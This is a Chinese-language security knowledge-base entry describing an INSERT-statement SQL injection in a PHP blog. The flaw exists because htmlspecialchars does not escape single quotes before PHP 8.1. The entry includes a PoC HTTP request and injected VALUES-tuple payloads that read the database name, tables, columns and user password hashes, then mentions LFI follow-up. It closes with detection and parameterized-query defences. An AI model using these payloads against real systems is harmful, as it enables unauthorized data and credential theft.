---
id: web-generic-sqli-insert-htmlspecialchars-single-quote-tuple-values-readback
title: 文章提交 INSERT 注入：PHP htmlspecialchars 默认不转义单引号，content 单引号闭合 VALUES 元组追加 `('a',(database()),'a')` 行，子查询结果落库后在前台列表回读
type: scenario
domain: web
path: web/generic/sqli
technique: insert-injection-htmlspecialchars-tuple-subquery-readback
tags:
- sqli
- php
- insert
- htmlspecialchars
- single-quote
- values-tuple
- subquery
- readback
- mysql
- code-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1326
  verified_at: '2026-12-16T16:54:49+08:00'
  notes: 已对照原文与图01-02核对：post.php 源码 htmlspecialchars 默认不转义单引号、INSERT INTO posts VALUES 拼接、content=1','4'),('a',(database()),'a 闭合追加元组并在 user.php 回读 miniblog/posts,users/username,password 等均与原文一致；无 CVE/版本；未执行 PoC。
url: /docs/web/generic/sqli/web-generic-sqli-insert-htmlspecialchars-single-quote-tuple-values-readback/
draft: false
kb_aliases:
- insert 注入 htmlspecialchars
- htmlspecialchars 单引号 SQL 注入
- INSERT VALUES 元组闭合注入
- 追加行回读注入
- post.php content 注入
- 单引号闭合 insert
---

## 一句话结论

当 PHP 用 `htmlspecialchars()` 处理表单再拼进单引号包裹的 `INSERT INTO ... VALUES(...)` 时（PHP 8.1 之前 `htmlspecialchars` 默认 `ENT_COMPAT` 只转义双引号、**不转义单引号**），攻击者可在 `content` 里用 `'` 闭合当前元组并追加新元组：`1','4'),('a',(database()),'a` 会拼成 `VALUES(NULL,'1a','1','4'),('a',(database()),'a','<username>')`，把 `(database())`/`(select ...)` 当列值写入数据库，随后在展示自己文章的页面（user.php）原样回读，一次请求拿到库名/表名/列名/用户口令哈希。

## 原理

- **过滤失效点**：源码 `$title = htmlspecialchars($_POST['title']); $content = htmlspecialchars($_POST['content']);`，随后 `$sql = "INSERT INTO posts VALUES(NULL,'{$title}', '{$content}','{$username}')";`。`htmlspecialchars` 在 PHP 8.1 之前默认 flags 是 `ENT_COMPAT`（只转义 `"`），单引号 `'` 原样保留；SQL 字符串用单引号包裹，所以 `'` 仍是有效的闭合字符。作者原话：“通过 htmlspecialchars 函数，基本没有什么用”。
- **闭合 VALUES 元组追加行**：输入 `content=1','4'),('a',(database()),'a`，代入模板：
  ```sql
  INSERT INTO posts VALUES(NULL,'1a', '1','4'),('a',(database()),'a','<username>')
  ```
  `'1','4'` 补齐第一个元组剩下的列，`'),('a',(database()),'a` 另起一个元组，模板末尾的 `','{$username}')` 正好把这个新元组的最后一列（username）补上。列顺序为 `(id, title, content, username)`，`(database())` 落在 `title` 列。
- **回读通道**：登录后 user.php 执行 `SELECT * FROM posts WHERE username='{$_SESSION['username']}'` 并打印每行的 `<h1>{$row['title']}</h1><p>{$row['content']}</p>`。新插入的行 username 是提交者自己，所以 `title` 列里的函数/子查询结果直接显示在页面上——INSERT 语句没有结果集，但通过「写库 → 前台展示自己文章」把查询结果带出来。
- **数据外带**：把 `(database())` 换成 `(select group_concat(table_name) from information_schema.tables where table_schema = database())`、`(select group_concat(column_name) from information_schema.columns where table_name = 0x7573657273)`、`(select group_concat(username,password) from users)` 等，逐次从列表页读出库名 `miniblog`、表 `posts,users`、列 `username,password` 及 admin 等用户的 md5 口令。
- **其它过滤**：`$username = addslashes($_SESSION['username'])` 只影响第 4 列；`strlen($_POST['content'])>255` 限制 payload ≤255 字节（上述子查询 payload 都在限制内）；`strlen($_POST['title'])>15` 限制 title。

## 触发条件

- 应用用 PHP `htmlspecialchars()`（PHP < 8.1 默认 flags，或显式未加 `ENT_QUOTES`）处理输入后直接拼入单引号字符串的 `INSERT INTO ... VALUES(...)`；无参数化查询；
- 需要登录会话（本例提交文章要登录）；
- 提交的数据能写入并在之后被展示（自己的文章列表/详情等），才能回读子查询结果；
- `content` 长度限制足够容纳 payload（本例 255 字节）。

## 利用步骤

1. 定位文章提交接口 `POST /post.php`，读源码确认 `htmlspecialchars` + `INSERT INTO posts VALUES(NULL,'{$title}','{$content}','{$username}')`。
2. 先确认过滤：`content=1'` 提交后应成为合法 INSERT（若被转义成 `\'` 则注入不成立）。
3. 闭合元组追加行并读库名：`title=1a&content=1','4'),('a',(database()),'a`；提交后访问 user.php 看到自己新文章标题为 `miniblog`（原文结果）。
4. 读表名：`content=1','4'),('a',(select group_concat(table_name) from information_schema.tables where table_schema = database()),'a` → 标题显示 `posts,users`。
5. 读列名：`... (select group_concat(column_name) from information_schema.columns where table_name = 0x7573657273),'a` → `username,password`。
6. 读数据：`... (select group_concat(username,password) from users),'a` → 得到 admin 等用户 md5 口令，登录后台/管理员账号。
7. 拿到管理员凭据后，后台若有文件包含可用 `php://filter/read=convert.base64-encode/resource=...` 继续读文件（原文后续为常规 LFI 步骤）。

## PoC

```http
POST /post.php HTTP/1.1
Host: target
Cookie: PHPSESSID=<登录会话>
Content-Type: application/x-www-form-urlencoded

title=1a&content=1','4'),('a',(database()),'a
```

```sql
-- 拼出的 INSERT 语句
INSERT INTO posts VALUES(NULL,'1a', '1','4'),('a',(database()),'a','<username>')
-- 新行 title 列 = database()，在 user.php 文章列表中以标题显示
```

```text
# 依次替换子查询（保持同一 payload 结构）：
content=1','4'),('a',(select group_concat(table_name) from information_schema.tables where table_schema = database()),'a
content=1','4'),('a',(select group_concat(column_name) from information_schema.columns where table_name = 0x7573657273),'a
content=1','4'),('a',(select group_concat(username,password) from users ),'a
```

## 变体与关联

- 变体：`title` 字段同样只经 `htmlspecialchars`，也可作为注入点（长度 15 限制更严）。
- 变体：单引号改为双引号包裹的 SQL 时，`htmlspecialchars` 默认会转义 `"`，需另找入口（如 `ENT_QUOTES` 未开或 addslashes 反向问题）。
- 关联：[[web-generic-sqli-insert-visible-field-function-readback]]（同为 INSERT 写可见字段回读，那条是双引号参数直拼的 RapidCMS）；[[web-generic-xss-htmlspecialchars-single-quote-attribute]]（htmlspecialchars 默认不转义单引号在 XSS 属性上下文的另一面）；[[web-generic-sqli-php-insert-helper-value-timeblind]]（INSERT 值不转义的时间盲注变体）。
- 边界：PHP 8.1+ 默认 `ENT_QUOTES` 或代码显式传 `ENT_QUOTES` 时单引号被转成 `&#039;`，注入失效；使用 PDO 预处理/`mysqli_prepare` 失效；列数/类型不匹配、`strict` 模式、或插入后不展示给提交者时需换时间/报错通道。

## 检测与防御

- 检测：源码中 `htmlspecialchars` 结果进入 SQL 字符串拼接（尤其 `INSERT ... VALUES`）；请求参数出现 `')`、`),('`、`information_schema`、`group_concat`、`0x` 十六进制表名。
- 防御：所有 SQL 用参数化查询/预处理（`mysqli_prepare`/PDO 占位符）；不要用 `htmlspecialchars` 当 SQL 转义；字符串长度校验不能替代转义；数据库账号最小权限；展示页输出做 HTML 编码。
